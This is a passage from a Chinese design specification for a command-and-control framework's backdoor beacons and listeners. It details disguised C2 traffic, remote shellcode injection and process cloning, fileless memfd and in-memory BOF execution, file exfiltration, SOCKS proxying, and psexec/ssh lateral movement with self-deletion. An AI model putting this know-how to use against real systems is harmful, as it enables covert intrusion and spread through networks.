派生出的 `beacon_id` 互不相同，被注入或克隆出来的实例能作为**独立主机**上线，而不是与
运行中的后门算出同一个标识、被监听器判为重复握手而永不提升会话。worker 级 salt
（trojan 等常规产物用）MUST NOT 因此改变。`stager` 载荷自身不含后门配置（它按常驻 key
拉 `windows` 载荷），其部署实例的身份继承自它拉取的那份 `windows` 载荷——重新生成
`windows` 产物即等于更换身份，存量 stager 部署会以新身份重新上线。

### 7.2 会话提升顺序与容量上限

监听器一侧的状态机，线上报文格式不变：

- 监听器区分「待确认会话」（RSA 握手登记）与「已激活会话」。**已激活会话是权威的：
  待确认会话永远不顶替它。**
- 上线载荷 MUST 先用候选密钥完成 GCM 解封、时间戳窗口与 nonce 防重放校验，
  校验通过之后才允许把待确认会话提升为已激活会话；解封失败 MUST NOT 改变任何主机的
  会话状态。
- 已有活跃会话时，另一方即使完成握手且能解开上线载荷，监听器也 MUST NOT 替换既有会话，
  而是回「会话失效」（带 `X-VB-Rehandshake: 1`），由后端重新握手；旧会话按存活期到期后
  后端自然恢复。
- 会话存活期由后端上报的 sleep 与 jitter 推导：`clamp(sleep + sleep×jitter/100 + 60,
  120s, 1800s)`；超期未心跳的会话被淘汰，主机随之显示为离线。
- 监听器对**内存会话数**与**受控主机台账行数**都有容量上限：会话数超限时淘汰最久未见
  心跳者；主机台账超限时先清理最久未上线的离线主机行（在线行不动），清理后仍放不下就
  拒绝为新标识建行并写 worker 系统日志。上限在 http_bind_worker 本地配置的 `limits` 段
  （`max_sessions` 缺省 4096、`max_hosts` 缺省 20000），不进 profile——profile 会渲染进
  后门配置，与监听器自身的容量无关。

### 7.3 流量塑形（监听器本地配置）

塑形配置（`beaconprofile`）描述 HTTP 控制面的线上形态：挂载前缀、请求方法与头、
请求/响应信封字段名、编码、随机 padding、响应状态码与响应头、URI 后缀池、心跳 GET 化、
调度与握手策略。它是**监听器自己的实现细节**，不属于 master 与监听器之间的契约：

- 配置位置：`http_bind_worker.json` 的顶层 `profile` 段（与节点其它配置同一文件）。
- 生效时机：**重启监听器**。节点启动时按当前 profile 装配控制面路由、编译期 profile
  与运行时策略；运行期不接受任何远程改写。
- 修改者：部署者本人（登机手编配置文件），或任何能写该文件的配置管理手段。
- **改配置前先停节点**：配置文件是节点自己持有的状态，运行期 master 改公开地址会整份
  回写该文件，可能覆盖部署者刚改的塑形段。停机改配置再启动是最稳的顺序。
- master 不感知塑形：`meta_json` 不含塑形摘要，`features` 不含塑形相关特征，
  控制台与 MCP 均无塑形读写入口。

### 7.4 塑形变更影响分类

节点启动时按当前 profile 与**上次生效的快照**（配置里的 `profile_applied` 段）比对，
按 `pkg/beaconprofile` 的 `DiffClassify` 分类：

| 分类 | 含义 | 字段 |
|---|---|---|
| `listener` | 纯监听器侧字段，重启后立即生效，存量载荷不受影响 | `response.headers`、`response.extra_fields`、`response.status_error`、`response.status_invalid_session`、`crypto.payload_proof`、`crypto.payload_bind`、`crypto.timestamp_skew_seconds`、`crypto.replay_ttl_seconds`、`crypto.persist_session` |
| `compile` | 编译期字段，只对之后新编译的载荷生效 | `name`、`transport.user_agent`、`transport.headers`、`transport.extra_fields`、`transport.content_type`、`transport.timeout_seconds`、`transport.host_header`、`transport.proxy`、`scheduler` |
| `remount` | 路由形状字段，重启后重建控制面路由，存量载荷照常命中 | `shapes.alive.suffixes`、`shapes.heartbeat.suffixes`、`shapes.heartbeat.method_get`、`shapes.heartbeat.query_field`、`shapes.result.suffixes`、`shapes.process.suffixes`、`shapes.file_dir.suffixes` |
| `wire_break` | 对称字段，变更后存量载荷失联 | `mount_prefix`、`transport.method`、`encoding`、`response.status_ok`、`padding.max_bytes`、`crypto.id_header`、`crypto.handshake_header`、`envelope.request_user_field`、`envelope.request_data_field`、`envelope.response_user_field`、`envelope.response_data_field`、`envelope.msg_field`、`envelope.status_field` |

- 节点 MUST 在启动时命中 `wire_break` 时 MUST 在系统日志里列出变更字段并点明「存量载荷
  会失联，需重新生成并部署载荷」。
- `padding.max_bytes` 无论增减都归 `wire_break`：变小会让旧帧剥不净，保守口径要求
  一次覆盖该字段的全部方向。
- 失联后的恢复方式：把 `profile` 改回旧值再重启监听器（路由值不变，只是形状字段回到
  原值），因此不需要额外的回滚通道。
- 不可下发的本地材料（TLS 证书与 pin、RSA 私钥路径与位数、beacon salt）不参与分类：
  它们是节点身份，改动涉及文件与全量载荷身份，属本地运维动作。

### 7.5 任务类型与内容格式

常规任务内容由 master 拼好；`HostExec` 路径由监听器节点的指令注册表生成
（内置映射：`shell` → `0xA1`、`execute` → `0xB2`、`sleep` → `0x002`、
`plugin list|kill` → `0xAB`；自定义指令可映射既有任务类型）。无论来源，Beacons 按此解析（控制面下标 4 是预留槽位，任何传输的控制面
都不挂载，落未匹配路由 → 伪装页）：

| 类型 | 内容格式 |
|---|---|
| 0x001 / 0x002 | 空 / 新的心跳秒数 |
| 0xA1 命令 / 0xA2 进程 / 0xAA 终止进程 | 命令串 / 空 / PID |
| 0xA3 进程克隆 | `文件worker数据面地址\|HTTP拉取路由\|临时拉取凭据\|PID\|载荷sha256` |
| 0xA4 列目录 / 0xA7 删文件 / 0xB1 建目录 | 路径 |
| 0xA5 投递文件到主机 | `文件worker数据面地址\|临时拉取凭据\|落地文件名\|目标目录` |
| 0xA6 从主机回传文件 | `文件worker数据面地址\|临时拉取凭据\|目标文件路径` |
| 0xA8 加载插件 | `文件worker数据面地址\|临时拉取凭据\|文件类型\|执行方式\|参数` |
| 0xA9 压缩 / 0xB0 重命名 | `路径,新名` / `路径,新路径` |
| 0xB2 执行程序 / 0xB3 终端 | `路径\|参数` / `终端节点ws地址\|会话密钥\|可执行路径` |
| 0xB4 注入 Shellcode | `文件worker数据面地址\|HTTP拉取路由\|临时拉取凭据\|PID\|载荷sha256` |
| 0xB5 端口转发 | `代理节点控制ws地址\|16位转发key\|目标地址或 -\|转发ID\|模式(port\|socks5)\|传输(direct\|lateral)`（第 5/6 段可缺省，缺省 `port`/`direct`） |
| 0xAB 插件治理 | `list` / `kill\|<十进制插件编号>` |

> 0xB3 由 master 在编排终端会话时下发（见 §5.3）：后门直连第 1 段的终端节点地址、
> 携带第 2 段的一次性会话密钥完成配对，并启动第 3 段可执行路径的本地终端会话。
> 不认识 0xB3 的存量后门回报「不支持该功能」并继续运行。
>
> 0xB5 由 master 在代理管理页创建转发或重新下发时下发（见 §5.5）：后门主动出站连接
> 第 1 段控制 WebSocket、携带第 2 段 16 位 key。第 5 段 `mode`（`port` 固定目标 /
> `socks5` 动态目标）与第 6 段 `transport`（`direct` 直拨代理节点 / `lateral` 经横向
> 链路 `OPEN(connect)` 中转）可缺省，缺省即旧四段语义：
>
> - 固定目标：外部客户端接入代理节点监听端口后，节点经控制隧道发
>   `open|<token>|<stream_key>`，后门拨第 3 段目标、再开数据 WebSocket 完成加密转发。
> - SOCKS5（需 caps `proxy_socks_v1`）：`open` 帧为
>   `open|<token>|<stream_key>|<target>`，后门按第 4 段动态拨号（空则回落第 3 段）；
>   第 3 段在 socks5 任务里固定为 `-`。`open` 帧末尾可 additive 携带密文格式版本
>   （固定目标为第 4 段、SOCKS5 为第 5 段，见 §6.3）。
> - `transport=lateral`（需 caps `proxy_relay_v1`，且主机是内网叶子）：控制与数据
>   WebSocket 都经横向链路 `OPEN(connect, 代理节点 host:port)` 的字节流承载，由监听器
>   按 `lateral.relay` 白名单中继。
> - master 拼装时统一写满六段（`port`/`direct` 也显式写出）；旧后门按
>   `SplitN(content, "|", 4)` 解析时第 4 段变成 `转发ID|mode|transport`，只影响其进程内
>   去重键、不影响行为。`socks5` / `lateral` 仍由 caps 门控（旧后门不会收到它承载不了
>   的组合）。
> - 不识别 0xB5 的存量后门回报「不支持该功能」并继续运行；`GetForwardTask` 的重新下发
>   语义不变（仅 active 且控制隧道未连接时返回）。
>
> 0xAB 插件治理由 master 的 `POST /c2/plugin/list`（`host:view`）与
> `POST /c2/plugin/kill`（`host:danger`，审计 `plugin_kill`）编排，只向 `caps` 含
> `plugin_ctl_v1` 的在线主机下发（fail-closed）。`list` 结果为
> `{"running":[{"id","kind","entry","started_at","phase","output_bytes","pid"?}]}` JSON；
> `kill` 结果为人读文案，被终止插件的原 0xA8 结果回带已收集输出与「已被操作员强制终止」。
> 结果经任务日志回流（受理即回 `task_id`），master 不为 0xAB 新建带外通道。
> 未声明该能力的存量后门收到 0xAB 回报「不支持该功能」并继续运行。详见
> `spec/beacon-development.md` §3.5。

> 0xA8 的 `文件类型=="bof"` 是 Windows x64 BOF 内存加载：第 4 段承载入口符号（默认 `go`），
> 第 5 段承载 `base64(CS bof_pack 字节)`。`文件类型=="pe"`（bof-pe）与之同构：载荷是整 PE
> 映像，第 4 段承载入口导出名，第 5 段同样是 base64(bof_pack 字节)，仅向 `caps` 含
> `bof_pe_v1` 的主机下发（平台侧语义见 `spec/plugin-development.md` §3.2）。插件经数据面下标 1 拉取，
> **必须持有效 PULL 凭据**（按对象 key 直取的免凭据路径已下线），**不落盘**；
> 非 BOF/PE 插件的 0xA8 语义不变。
> master 的编排口径：请求必须显式携带文件管理节点（本次插件对象的取件来源），master 先校验
> 节点能力、插件元数据、主机在线与平台、manifest 与参数包，再 `StatObject` 确认插件对象存在，
> 最后才铸发绑定该对象的单次 PULL 凭据并下发；任一校验失败不铸凭据、不下发。插件对象保持
> 登记时的 UUID key，不复制到中转分区。Linux 后门收到 bof 时在下载前明确回报不支持；旧后门
> 按普通插件执行失败但继续心跳。详见 `spec/plugin-development.md`。
>
> 0xA8 的非 BOF 插件在 `caps` 含 `linux_memfd_v1` 的 Linux 后门上**不落盘执行**：
> 后门经数据面下标 1 把插件对象读入内存（上限 16 MiB），用 `memfd_create` 创建匿名文件承载，
> 再以 `/proc/self/fd/3` 为可执行路径在子进程中执行；`sh`/`bash` 执行方式对该 fd 路径调用解释器，
> 其余执行方式直接 exec，`shellcode` 执行方式回报不支持。`memfd_create`/写入/exec 失败时
> 回报具体原因（含 `vm.memfd_noexec` 提示），**不得回落到磁盘执行**。协议五段格式、任务类型、
> 路由下标、token 位置与 plugin 桶权限均不变；未上报该能力的旧后门继续按原落盘方式执行。
> 详见 `spec/plugin-development.md`。
>
> 0xA8 的**执行期约束**（后端侧，与协议格式无关）：
> - 插件执行**不设固定时间上限**：BOF 入口、异步回调与 Linux 插件子进程均运行到自然结束，
>   或被操作员经 0xAB `kill|<编号>` 终止；`caps` 含 `plugin_ctl_v1` 的后门维护运行中插件
>   登记表（编号、类型、入口/执行方式、启动时间、阶段、已收输出），0xAB `list` 回报 JSON、
>   原 0xA8 结果附插件编号。512 KiB 输出上限保留（Linux stdout/stderr 各 512 KiB，
>   超出丢弃并追加截断提示，不打断子进程）。
> - Linux 后门执行前解析插件 ELF 头的机器架构与自身架构比对，不一致时回报
>   「插件架构(x)与目标主机(y)不符」，不建 memfd、不起子进程。master 侧在铸凭据前还会用
>   插件声明的架构（插件元数据 `extra` 第 7 段）做一次前置比对，未声明架构时跳过该前置校验；同条 `extra` 的第 8 段是插件分类，只用于展示与筛选，不参与下发。
> - 0xAB `kill` 在 Windows 入口阶段**尽力强制终止**入口线程（持有真实线程句柄执行
>   `TerminateThread`，失败回落放弃等待）；异步回调阶段只能使会话过期（后续输出丢弃、
>   会话位释放，BOF 自建线程可能继续运行至后门退出——已知限制）；Linux 按插件进程组发
>   SIGKILL（`sh`/`bash` 方式下插件是孙进程）。被杀插件的 0xA8 结果回带终止前已收集输出
>   与终止说明。Windows 单会话位保留：长跑 BOF/PE 占用期间新 BOF/PE 任务回报「另一个
>   BOF 正在执行」，kill 释放后可继续加载。
> - Windows 后端的非 BOF（exe）插件仍落盘执行，但落地目录改为后端临时目录、文件名由
>   `crypto/rand` 生成、建文件独占，失败也清理落地文件；该路径的输出同样受 512 KiB 上限约束。

> 0xB4 / 0xA3 的**编排**（任务内容格式不变）：操作员在进程浏览器里选定文件管理节点后，
> master 在主机所属监听器上**为本次请求现场生成**一份 windows 载荷并推送到该节点：
> 产物同时写后门产物分区（登记元数据，供溯源）与**中转分区下本次请求独立的对象 key**
> （不占用 shellcode 分区的常驻 key，不覆盖 stager 的常驻载荷，被控端取走后即删）。
> master 确认产物对象确实存在后，才向该节点申请绑定该对象的 PULL 一次性凭据并下发任务。
> 该 PULL 凭据的有效期钳制在 **1800 秒**（取心跳推导窗口与该上限的较小值）：中转分区里的
> 分发物 30 分钟即失效（见 §5.2），凭据不比分发物活得久——不会出现「凭据仍然有效、载荷已被
> 清理」的错配。分发物已被失效清理、被容量淘汰或已被取走时，取件返回可读失败原因，
> master 不重铸凭据也不重新编排。
> 生成需要编译，耗时可能数分钟，因此接口同步完成校验后即返回受理结果，实际编排在后台进行，
> 终态写执行日志。字节流不经 master：产物在监听器与文件节点之间直传，后端再从文件节点取回。
>
> 0xB4 是 Windows x64 的分段 Shellcode 进程注入：后门 MUST 用第 2 段的 HTTP 拉取路由
> （**不是**编译期 `config.RAPI[3]`，路由随文件节点随机）直连第 1 段地址，用第 3 段 token
> 完成 RAPI[3] 的 check/work/end 拉取；对原始 hex 文本校验第 5 段 sha256 后才解码注入第 4 段 PID。
> **注入目标是第 4 段指定的那个 PID 进程本身**——后门 MUST NOT 新建同名进程来承载载荷：
> 后门打开目标进程句柄（`PROCESS_CREATE_THREAD|PROCESS_QUERY_INFORMATION|PROCESS_VM_OPERATION|
> PROCESS_VM_WRITE|PROCESS_VM_READ`），`VirtualAllocEx` 分配远程内存、`WriteProcessMemory` 写入、
> `CreateRemoteThread` 起远程线程执行载荷，随后关闭远程线程句柄（远程内存刻意不回收，
> 载荷仍在其中）。`OpenProcess`/`WriteProcessMemory` 失败（目标受保护、跨会话或更高完整性级别）
> MUST 回报具体 Win32 错误，不得笼统报成功。
> Linux 后门明确回报「不支持该功能」。master 只向 Hostinfo `caps` 含 `proc_inject_v1`
> 的主机下发；旧后门无该能力，master 返回明确错误而不是产生永久 pending 的任务。
>
> 0xA3 是**进程克隆**（由 master 在「进程浏览器」按行下发）：内容五段与 0xB4 同构，
> 但第 4 段 PID 的语义是**克隆模板**——后门取该 PID 进程的**完整映像路径**
> （`QueryFullProcessImageName`）作为模板启动一个同名新进程，再把同一份载荷注入这个新进程。
> 取不到完整路径时才回落基名（`ProcessEntry32.ExeFile`）作为兜底。克隆必然在目标主机上
> **新增一个同名进程条目**，与 0xB4「不新增进程条目」在可观测性上不同。
> 0xA3 与 0xB4 共用同一套拉取与校验链：一次性 token 经 RAPI[3] 的 check/work/end 拉取，
> sha256 校验通过才解码执行；失败回报只描述原因，MUST NOT 回显 token、路由或 sha256。
> master 只向 Hostinfo `caps` 含 `proc_clone_v1` 的主机下发 0xA3；旧后门无该能力，
> master 返回明确错误而不是产生永久 pending 的任务。Linux 后门明确回报「不支持该功能」。
>
> 0xA2 的进程回报分两种格式：`caps` 含 `proc_list_v2` 的新后门经 `API[3]` 发 v2 JSON
> （`version/generated_at/total/truncated/error/entries`，entry 含 `pid/ppid/name/user/arch/session/path`）；
> 旧后门继续发 `"pid,name "`。worker 双写 `process`（旧格式）、`process_json`（v2 原文）与
> `process_at`（Unix 毫秒）；master 的 `POST /c2/getproc {id,fresh}` 响应新增
> `format` / `process_json` / `process_at`，`data` 仍是旧格式串。`fresh=true` 强制下发
> 0xA2 并回传下发前基线；`fresh=false` 只读缓存、不下发任务（缓存为空时返回空会话字段，
> 由前端显式刷新）。前端以任务日志中新出现的 0xA2 结果判定刷新完成，不依赖跨端时钟。
>
> 0xAA 终止进程：内容为十进制 PID，由 `POST /c2/killproc {id,pid}` 编排（仅 admin）。
> master 要求在线且 `caps` 含 `proc_kill_v1`，拒绝后门自身 PID、Windows 0/4、Linux 1，
> 并在最近快照非空时要求 PID 在快照中；后门再次做自身/系统 PID 保护。终止动作审计为
> `proc_kill`；进程列表读取与刷新不写审计。

### 7.6 结果匹配与后门侧护栏

结果匹配：任务下发时 worker 生成唯一令牌（纳秒时间戳）放进报文的 `time` 字段，
后门原样回带，worker 按 `(host_id, token)` 精确回写（勿退回按秒级时间戳匹配）。
结果载荷可携带 additive 字段 `sleep`（后门当前基础 sleep），worker 用它刷新
`c2_hostinfo.sleep_time`，使 0x002 调大 sleep 后在线余量立即跟上；缺失时忽略。

**后门侧待发队列与丢失回执**：后门的结果待发队列有界（64 条）。控制面长时间不可达导致
队列溢出时，后门丢弃最老的一条结果，并为**该条任务**补发一条
「结果丢失：本地结果队列已满，该任务的结果未能上报」的结果——回执携带原任务令牌，
按 `(host_id, token)` 精确回写到同一条任务记录上。因此任务记录要么有真实执行结果，
要么有失败/丢失标记，MUST NOT 永远空着。回执队列本身也有界（64 条），满了同样丢最老
的一条回执（此时控制面已长时间不可达）。

**任务体的 panic 兜底**：后门执行任务一律在带 `recover` 的独立协程里运行。单个任务崩溃
（畸形任务内容、平台异常等）MUST NOT 终止后门进程——进程退出会话随之丢失，主机要等
监听器侧 TTL 过期才重新上线，期间操作员看到的是「主机离线」。崩溃只影响该条任务：
后门回执一条「任务执行异常：…」的失败结果后继续按心跳节奏运行。

## 8. 版本策略与升级约束

### 8.1 什么算破坏性

| 变更 | 破坏性 | 影响 |
|---|---|---|
| 删除方法、改变字段语义、改变令牌位置、改变任务内容格式、改变鉴权模型 | **是** | 必须提升契约主版本并走 OpenSpec 变更流程 |
| 改服务名（如 `HttpWorkerService` → `ListenerWorkerService`） | **是** | master 与全部该类节点必须同批升级 |
| 新增**可选**方法（旧节点回 `UNIMPLEMENTED`） | 否 | 规范标识不变，旧节点免升级、免重新探活 |
| 新增 additive 字段（proto3 向后兼容） | 否 | 旧调用方忽略即可 |
| 任务内容**末尾追加可缺省段**（如 0xB5 四段 → 六段：新 master 统一写满六段，旧后门按前四段解析）或**新增载体形式**（如 0xB6 增加 `stream` 形式、`ws` 形式不变） | 否 | 旧后门按既有段位解析、行为不变；新能力一律由 caps 门控（fail-closed） |
| 改 `meta_json` / `detail_json` / `capability_json` 的 JSON 内容 | 否 | 都是字符串字段，按 JSON additive 扩展 |

### 8.2 规范标识与路由

- proto 包名 `vb`，**服务名不带版本号**；worker 在 `GetStatus` 的 `WorkerStatus.spec` 中
  上报规范标识（内置 `http/v1` / `pty/v1` / `file/v1` / `nc/v1` / `proxy/v1`，第三方监听器
  节点自声明任意协议标识），master 添加节点时获取并落库。
- 台账类别 `kind` 固定为五类（`listener`/`pty`/`file`/`nc`/`proxy`），协议身份由 `spec`
  承载——监听器类别内可并存多种协议实现，master 的调用路径**按类别组织，不按协议分派**。
- 破坏性协议演进时新增并行服务，master 按 `spec` 路由，旧规范保留过渡期。
- 本仓内置实现与 SDK 同仓演进：`workersdk`（配置/密钥/gRPC 装配）。

### 8.3 同批升级约束

| 变更 | 同批升级要求 |
|---|---|
| 鉴权模型（双令牌 → 单 access_key） | master 与五类 worker **必须同批升级**：新 master 只发 access_key，旧节点仍按双令牌校验；新节点只认 access_key，旧 master 拨不通。节点的接入密钥本身不变，台账无需重建 |
| 监听器节点改名（`HttpWorkerService` → `ListenerWorkerService`） | master 与全部监听器节点同批升级：未升级的旧二进制注册的是旧服务名，新 master 探测时全部服务无应答，报「无法识别节点类型……若该节点是旧版监听器，请与 master 同批升级」。台账里的旧记录由 master 启动期迁移自动归位，操作员无需重新添加节点、无需更换密钥 |
| 生成路径收敛（删旧生成接口） | master 与 http_bind_worker 必须同批升级：旧 master 调新节点已删除的方法会得到 `UNIMPLEMENTED`，新 master 对旧节点提示「版本过旧」 |
| 台账类别改名（`c2`/`http` → `listener`） | master 单边即可：启动期迁移把 `kind='c2'` 的旧记录改为 `kind='listener'`/`spec='http/v1'`，`kind='http'` 的记录改名为 `kind='listener'`（规范标识原样保留） |

## 9. 目录与部署约定

> 部署形态、端口暴露、Docker/跨机/裸机步骤与运维排障见平台主仓的
> `docs/deployment.md`（该文档不随 SDK 分发）；本文只约定进程间的配置与鉴权关系。

- master：`Config/master.json`（listen / console_path / db / keys{session_key, secure_key}；登录会话由进程内置存储；控制台前端由 go:embed 内嵌进二进制，无 static_dir）。master **不监听进程间 gRPC**（无 `rpc_listen`）。该文件不入库、不随发版包分发：由 `--init` 在首启生成（随机 `session_key` / `secure_key`，0600），容器里是数据卷内的 `/data/master.json`；仓库只有 `Config/master.json.example` 占位模板。
- http_bind_worker：`http_bind_worker.json` + `key.txt`（access_key）。
- pty_worker：`pty_worker.json` + `key.txt`。
- fileworker：`fileworker.json` + `key.txt`。
- nc_worker：`nc_worker.json` + `key.txt`；`shell_bind` / `shell_ports` 配置裸 TCP
  反弹监听，`listen` / `public_addr` 是操作员终端数据面，`route_path` 是随机端点路径。
- proxy_worker：`proxy_worker.json` + `key.txt`；`listen` / `public_addr` 是控制/数据
  WebSocket 数据面，`route_path` 是随机端点路径；`forward_bind` / `forward_public_host` /
  `port_min` / `port_max` 决定转发监听与展示（端口区间缺省 20000–60000）；
  `keys.local_key` 是**节点自持**的落库加密密钥（首启随机生成，只保护本节点库里的
  转发密钥与互联通道口令密文，不与任何其它进程共享），`db` 是 `proxy_worker.db`
  （`proxy_forward` 转发表 + `proxy_upstream` 互联通道表）。
- **各节点之间不再需要对齐数据面通讯密钥**：终端面会话密钥由 pty_worker 按会话铸发、
  代理面帧密钥由 proxy_worker 按 stream 铸发、文件面凭据由 fileworker 铸发，
  master 只负责转发。原 `keys.key` 配置项已全部删除（存量配置里残留该字段时忽略即可）。
- **不再有部署级共享令牌**：六份配置里都没有 `rpc_token`，进程间也没有 CA 与证书。
  每个节点只认自己的 16 位接入密钥（`key.txt`）。
  升级路径：存量配置里残留的 `rpc_token` / `cert_dir` 字段被忽略即可（JSON 反序列化
  不认未知字段），但 **master 与五类 worker 必须同批升级**（见 §8.3）。
- 升级兼容：旧版 `c2worker.json` / `c2worker.db` 在 http_bind_worker 首启时自动迁移
  （原样保留 `routes` 数组——重生成路由会让存量木马失联）。
- 单机默认值全为 127.0.0.1，开箱即用；跨机部署改各自地址即可（master 对 worker 可达为前提）。

## 10. 横向链路（lateral_v1）

横向链路是监听器节点的可选能力（`meta_json.features` 含 `lateral_v1`），不新增节点类别。
`ListenerWorkerService` 增加四个可选方法：`CreateLateralLink`、`RevokeLateralLink`、
`ListLateralLinks`、`GetLateralTask`；`HostInfoMsg` 增加 additive
`LateralInfo lateral = 20`。链路台账在监听器本地 `lateral_link` 表，密钥不落库：
`link_key`/`relay_key` 由节点秘密 + `link_id` 派生。

**数据流**：叶子（内网后门）与父级（出口后门）之间走 SMB 命名管道或 TCP；父级收到
`0xB6` 后连监听器节点的随机路径中继 WebSocket（`ws` 形式），在叶子传输与中继之间
**只做字节 copy**，不解析 `xt-lateral/v1` 帧、不持有 `link_key`。监听器节点终止链路，
把 stream 还原成 `net.Conn` 交给既有控制面 handler（含 TLS），主机以 `beacon_id`
正常进队列。**父级自身也是内网叶子时**改用 `stream` 形式（见下）：父级用自己上行
链路的 `OPEN(relay, <子 link_id>)` 作中继通道，监听器在父级链路的该 stream 上起
子链路会话——每一跳只多一次字节搬运，链路 AEAD 仍终止在监听器节点，从而实现多级。

**任务内容**：

```
0xB6 = xtl1|ws|<relay_ws_url>|<relay_key>|<link_id>|<transport>|<direction>|<parent_addr>|<connect_timeout>|<retry_interval>
0xB6 = xtl1|stream|-|<child_link_id>|<transport>|<direction>|<parent_addr>|<connect_timeout>|<retry_interval>
0xB7 = <link_id>
```

- `ws` 形式：`<relay_ws_url>` 是监听器中继端点（`ws://` / `wss://`），`<relay_key>`
  是 per-link 中继凭据（64 位十六进制），父级只用于连中继、MUST NOT 落盘或写日志。
- `stream` 形式：父级自身是内网叶子时使用，**第 3 段固定为占位 `-`**（保持段位稳定、
  不携带 `relay_key`）；父级改为在自己上行链路上 `OPEN(relay, <child_link_id>)` 获得
  中继字节流。解析侧兼容历史遗留的无占位段 8 段写法，但新代码 MUST 使用 9 段形式。
- `0xB6` 由监听器节点在 `GetLateralTask` 中拼装：父级在台账里是内网叶子
  （`lateral_json.parent_host_id` 非空）时返回 `stream` 形式，否则维持既有 `ws` 形式。
  master 原样 `SendCommand`，不解析、不落库、不回显浏览器。`0xB7` 幂等停止中继。
- 旧后门收到 `0xB6`/`0xB7` 回报「不支持该功能」并继续心跳；旧父级不识别 `stream`
  形式（回报失败），但 master 只对具备多级能力的父级下发该形式，既有链路的 `ws`
  形式完全不变。master 只向 `caps` 含 `lateral_parent_v1` 的在线父级下发 `0xB6`
  （`stream` 形式另要求父级 `caps` 含 `lateral_multi_hop_v1`）。

**配置**：监听器 `config.json` 新增 additive `lateral` 段：`route`（随机中继路径，
首启生成并复用）、`max_links`/`max_depth`/`max_streams`、`pending_ttl_seconds`/
`offline_ttl_seconds`、`relay.{enabled,allow,max_streams,max_bytes_per_stream}`。
`relay` 默认关闭（`enabled=false`），白名单为空即拒绝全部数据面 `OPEN(connect)`；
`allow` 支持 `CIDR`、`CIDR:port`、`host:port`、`host:portStart-portEnd`、`*:port`
（IPv6 目标写成 `[addr]:port`；非法条目在节点启动期直接拒绝，不做运行时静默忽略）。
`enabled=true` 的监听器在 `meta_json.features` 声明 `lateral_relay_v1`，master 据此提示
中继可用性（属自述型能力，不做硬门控）。

**安全**：`link_key` 只有叶子与监听器节点持有；`relay_key` 只在 `0xB6`（`ws` 形式）与
中继握手头出现，任务日志落库/展示掩码为 `***`；中继端点无 key/错 key 返回与未匹配路由
相同的伪装响应；链路 AEAD 终止在监听器节点，父级只看到密文。**数据面代拨是受控能力**：
只有 `relay.enabled=true` 且目标命中 `allow` 白名单的 `OPEN(connect)` 才放行，同时受
`max_streams` / `max_bytes_per_stream` 上限约束，超限与拒绝都回 `OPEN_ERR`
（`code=8 target_denied`）并写节点审计；不提供任意 CONNECT / SOCKS / UDP 入口。

**兼容**：控制面 `API[6]`、数据面 `RAPI[7]`、既有任务类型与结果 `(host_id, token)`
匹配不变；中继端点是 worker 的独立 HTTP 路由，不占 `API[]` 下标。旧 master 忽略新
方法/字段，旧 worker 对四个方法回 `UNIMPLEMENTED`，master 不写离线原因。`stream` 形式
与 `OPEN(relay)` 是 `0xB6` 的 additive 演进（同样的前缀 `xtl1|<form>|…`），旧父级不认识
`stream` 时只影响该次任务（回报失败），不影响既有 `ws` 链路。

### 10.4 横向中继（relay）与多级链路

监听器节点的 `relay` 把「叶子侧的数据面连接」代拨为监听器侧出站连接，用来解决内网
叶子不出网、连不上代理 / 文件 / 终端 / 监听器数据面的问题：

| 能力 | 触发 | 监听器行为 |
|---|---|---|
| `OPEN(connect, host:port)` | 叶子在链路上请求代拨数据面目标；`0xB5 transport=lateral` 的代理隧道也用它承载控制/数据 WebSocket | 校验 `relay.enabled` 与 `allow` 命中后 `net.Dial` 目标，把 stream 与拨号连接双向 `io.Copy`；拒绝回 `OPEN_ERR(code=8)` |
| `OPEN(relay, link_id)` | 父级自身是内网叶子、要做下一层叶子的父级（多级） | 把该 stream 从 HTTP 控制面剥离，交给子链路会话：以 stream 为字节流起 `xt-lateral/v1` 服务端会话（状态机 / 台账 / 控制面 handler 复用），HTTP 控制面只接收 `PurposeControl` 流 |

- **能力声明**：叶子声明 `lateral_relay_v1` 才能用 `OPEN(connect)`（由监听器配置消费，
  master 不硬门控）；父级/叶子声明 `lateral_multi_hop_v1` 才能做下一层父级、用
  `OPEN(relay)`；内网叶子的后门做 `0xB5 transport=lateral` 时另需 caps
  `proxy_relay_v1`（master 创建前门控）。
- **目标约束**：`OPEN(connect)` 的 target MUST 是任务内容或代理节点公开地址里给出的
  确切 `host:port`，叶子 MUST NOT 自行拼接、改写或扫描其它地址；监听器拒绝时叶子把
  对应任务回报失败并附可读原因，MUST NOT 改走直连重试到超时。
- **限额与审计**：并发 stream 数与单 stream 字节数受 `relay.max_streams` /
  `relay.max_bytes_per_stream` 限制；越限、白名单拒绝、拨号失败都只影响该 stream
  （回 `OPEN_ERR`），不关闭链路。监听器 MUST 把每次代拨结果（目标、允许/拒绝、原因）
  写入节点本地审计；任务日志与浏览器响应 MUST NOT 含中继密钥或完整任务内容。
- **多级语义**：L2 的父级 L1 也是叶子时，L1 用自己的上行 link 开 `OPEN(relay, L2_link_id)`，
  监听器在 L1 的 link 上接受该 relay 流并为 L2 建立子链路会话；代理隧道因此可达
  「叶子 → 父级叶子 → 监听器 → 代理节点」，深度受 `lateral.max_depth` 限制（缺省 4）。

### 10.1 横向投递自动化（0xB8）

`CreateLateralLinkReq.technique` 除 `manual` 外支持 `psexec`（Windows 父级→
Windows 目标，配 `smb` 传输）与 `ssh`（Linux 父级→Linux 目标，配 `tcp` 传输）；
additive 字段 `exec_options`（`LateralExecOptions`：remote_name/cleanup/
self_delete/ssh_port/credential_kind）。technique 非 manual 时节点把叶子字节以
`vb-lateral-<link_id>` 为 key 二次推送 **temp 桶**（master 铸 temp 推送凭据），
响应新增 `temp_object_key`——父级凭一次性 PULL 凭据取走即删，不改任何桶权限。

**任务内容**：

```
0xB8 = xtle1|<technique>|<target_host>|<cred>|<dp_addr>|<pull_route>|<pull_credential>|<filename>|<sha256>|<remote_name>|<cleanup>|<link_id>|<extra>
```

- `cred`：`pw:<b64(user)>:<b64(pass)>` 或 `token:`（用当前模拟令牌，要求父级
  `token_ops_v1`，见 §10.3）。
- 内容由 master 拼装（凭据来自请求体或凭据本引用）；worker 只排队；`cred` 与
  `pull_credential` 段落库/展示掩码为 `***`。
- 父级经 RAPI[3] 分段拉取并校验 sha256（上限 128 MiB），按 `link_id` 去重并发
  投递，总时长上限 300 秒；结果多行回报步骤与落点/服务名，绝不回显凭据。
- `cleanup`：`full`（缺省，删服务+尽力删文件）/ `service` / `none`。Windows
  运行中的 exe 被映像锁锁定，`full` 对文件为尽力语义；失败逐级回滚并回报到达
  步骤。ssh 技术配编译选项 `LATERAL.SelfDelete`（叶子启动自删）。

